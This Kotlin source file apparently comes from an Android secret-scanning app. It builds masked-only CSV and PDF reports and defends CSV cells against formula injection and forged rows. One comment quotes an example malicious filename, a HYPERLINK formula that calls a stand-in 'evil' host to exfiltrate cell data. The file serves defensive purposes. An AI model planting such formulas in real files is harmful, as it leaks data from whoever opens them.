// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

package com.awslabs.ferretscan

/**
 * Pure, testable report formatting — the Android counterpart to iOS
 * `ReportGenerator`. It turns a scan's flattened findings + summary into a CSV
 * string and a structured PDF model; the Android-specific rendering (PdfDocument)
 * and the SAF write live in [ReportExporter], which has no formatting logic of its
 * own. Splitting it this way keeps the field selection and the exact column/line
 * shapes unit-testable without an Android runtime.
 *
 * MASKED-ONLY INVARIANT (SPEC §7): every value that reaches a report comes from
 * [Finding.masked] / friendly titles / band labels / line numbers — NEVER from
 * [Finding.matchText], [Finding.contextBefore], or [Finding.contextAfter] (the raw
 * secret + surrounding text). This holds regardless of on-screen reveal state,
 * mirroring iOS, which likewise reads only `masked`. The exporter must therefore
 * never be handed raw values; the pure functions here simply never read those
 * fields, so even a findings list that happens to carry revealed raw text exports
 * only masks.
 */
object ReportBuilder {

    /** Aggregate counts for the report header, mirroring the Dashboard summary. */
    data class Summary(
        val folderName: String,
        val filesScanned: Int,
        val totalFindings: Int,
        val filesWithFindings: Int,
        val highRisk: Int,
    )

    /** One finding's report-safe projection — masked fields only. */
    data class Row(
        val fileName: String,
        val typeTitle: String,
        val confidenceLabel: String,
        val confidenceScore: Int,
        val line: Int,
        val masked: String,
        val validator: String,
        val assessment: String,
    )

    /** A file heading plus its findings, for the PDF's "Findings by File" section. */
    data class FileGroup(val fileName: String, val findings: List<Row>)

    /** Structured PDF content; [ReportExporter] lays this out onto pages. */
    data class PdfModel(
        val title: String,
        val folderName: String,
        val dateLine: String,
        val summaryLine: String,
        val groups: List<FileGroup>,
        // Shown in place of the file sections when nothing was found — a security
        // app must state a clean result explicitly rather than render a blank page.
        val emptyMessage: String?,
    )

    const val TITLE = "Ferret Scan Report"

    /** The report-safe projection of a flattened finding. Reads NO raw fields. */
    private fun row(f: FlatFinding): Row {
        val assessment = f.finding.verdictLabel.ifEmpty { "Uncertain" }
        return Row(
            fileName = f.fileName,
            typeTitle = f.finding.typeTitle,
            confidenceLabel = f.finding.confidence.label,
            confidenceScore = f.finding.confidenceScore,
            line = f.finding.line,
            masked = f.finding.masked,
            validator = f.finding.validator,
            assessment = assessment,
        )
    }

    /**
     * The CSV body. Columns match iOS exactly:
     * `File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment`.
     * Files are ordered by name (case-insensitive); findings keep their in-file
     * order. Every text cell is quoted and internal quotes are doubled, per RFC 4180.
     */
    fun csv(findings: List<FlatFinding>): String {
        val sb = StringBuilder()
        sb.append("File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment\n")
        findings
            .sortedWith(compareBy(String.CASE_INSENSITIVE_ORDER) { it.fileName })
            .forEach { f ->
                val r = row(f)
                sb.append(q(r.fileName)).append(',')
                    .append(q(r.typeTitle)).append(',')
                    .append(q(r.confidenceLabel)).append(',')
                    .append(r.confidenceScore).append(',')
                    .append(r.line).append(',')
                    .append(q(r.masked)).append(',')
                    .append(q(r.validator)).append(',')
                    .append(q(r.assessment)).append('\n')
            }
        return sb.toString()
    }

    /**
     * The structured PDF content. Groups findings by file (files with ≥1 finding
     * only), files ordered by name (case-insensitive, natural-ish), findings in
     * file order. When no file has findings, [PdfModel.emptyMessage] is set and
     * [PdfModel.groups] is empty.
     */
    fun pdf(summary: Summary, findings: List<FlatFinding>, dateLine: String): PdfModel {
        val groups = findings
            .groupBy { it.filePath }
            .map { (_, vals) -> FileGroup(vals.first().fileName, vals.map(::row)) }
            .sortedWith(compareBy(String.CASE_INSENSITIVE_ORDER) { it.fileName })

        val summaryLine = "${summary.filesScanned} files scanned · " +
            "${summary.totalFindings} findings in ${summary.filesWithFindings} files · " +
            "${summary.highRisk} high-risk"

        return PdfModel(
            title = TITLE,
            folderName = summary.folderName,
            dateLine = "Date: $dateLine",
            summaryLine = summaryLine,
            groups = groups,
            emptyMessage = if (groups.isEmpty()) "No sensitive data found." else null,
        )
    }

    /**
     * A single findings line as shown under a file heading in the PDF, mirroring
     * iOS: `type · confidence · Line N · masked`.
     */
    fun pdfFindingLine(r: Row): String =
        "${r.typeTitle}  ·  ${r.confidenceLabel}  ·  Line ${r.line}  ·  ${r.masked}"

    /**
     * A filename-safe stem for the exported files, e.g. `FerretScan-Report-<folder>`.
     * Mirrors iOS `sanitize`: `/` and spaces → `-`, then capped at 30 chars; also
     * strips other filesystem-hostile characters so a folder name can't inject path
     * separators or control chars into the suggested filename.
     */
    fun fileStem(folderName: String): String {
        val cleaned = folderName
            .map { c -> if (c == '/' || c == '\\' || c.isWhitespace() || c.isISOControl()) '-' else c }
            .joinToString("")
            .take(30)
        // Fall back to a stable stem when nothing meaningful survives sanitization —
        // e.g. an all-whitespace name collapses to only separators ("---").
        val stem = if (cleaned.all { it == '-' }) "scan" else cleaned
        return "FerretScan-Report-$stem"
    }

    /**
     * Quote a CSV cell (RFC 4180: wrap in quotes, double embedded quotes) AND
     * neutralize spreadsheet formula injection (CWE-1236). A cell that begins with
     * a formula trigger (`= + - @`, tab, or CR) is evaluated as a formula by
     * Excel/Sheets/LibreOffice even when quoted, so a scanned file literally named
     * e.g. `=HYPERLINK("http://evil"&A2)` would run/exfiltrate when the analyst
     * opens the report. We prefix such a cell with a single quote so the spreadsheet
     * treats it as literal text. The [fileName] column is the strongest vector (the
     * original filename reaches the cell verbatim), but every text cell goes through
     * here so all columns are covered.
     */
    private fun q(value: String): String {
        // displaySafe FIRST, and it is not redundant with the decode boundary: this is
        // a separate sink. A spreadsheet honours bidi overrides in a cell exactly as
        // Compose does, so a name that was neutralized for the screen must also be
        // neutralized on the way into the file — and `q` is reached by report rows
        // built from more than the decoded model. It also collapses any CR/LF to a
        // space, which stops a value forging an extra CSV row; quoting alone does not
        // prevent that for every consumer.
        val safe = value.displaySafe
        // The formula-injection guard runs on the neutralized text, so a leading
        // `=` that was hidden behind a zero-width character is still caught.
        val guarded =
            if (safe.isNotEmpty() && safe.first() in charArrayOf('=', '+', '-', '@', '\t', '\r'))
                "'$safe"
            else safe
        return "\"" + guarded.replace("\"", "\"\"") + "\""
    }
}
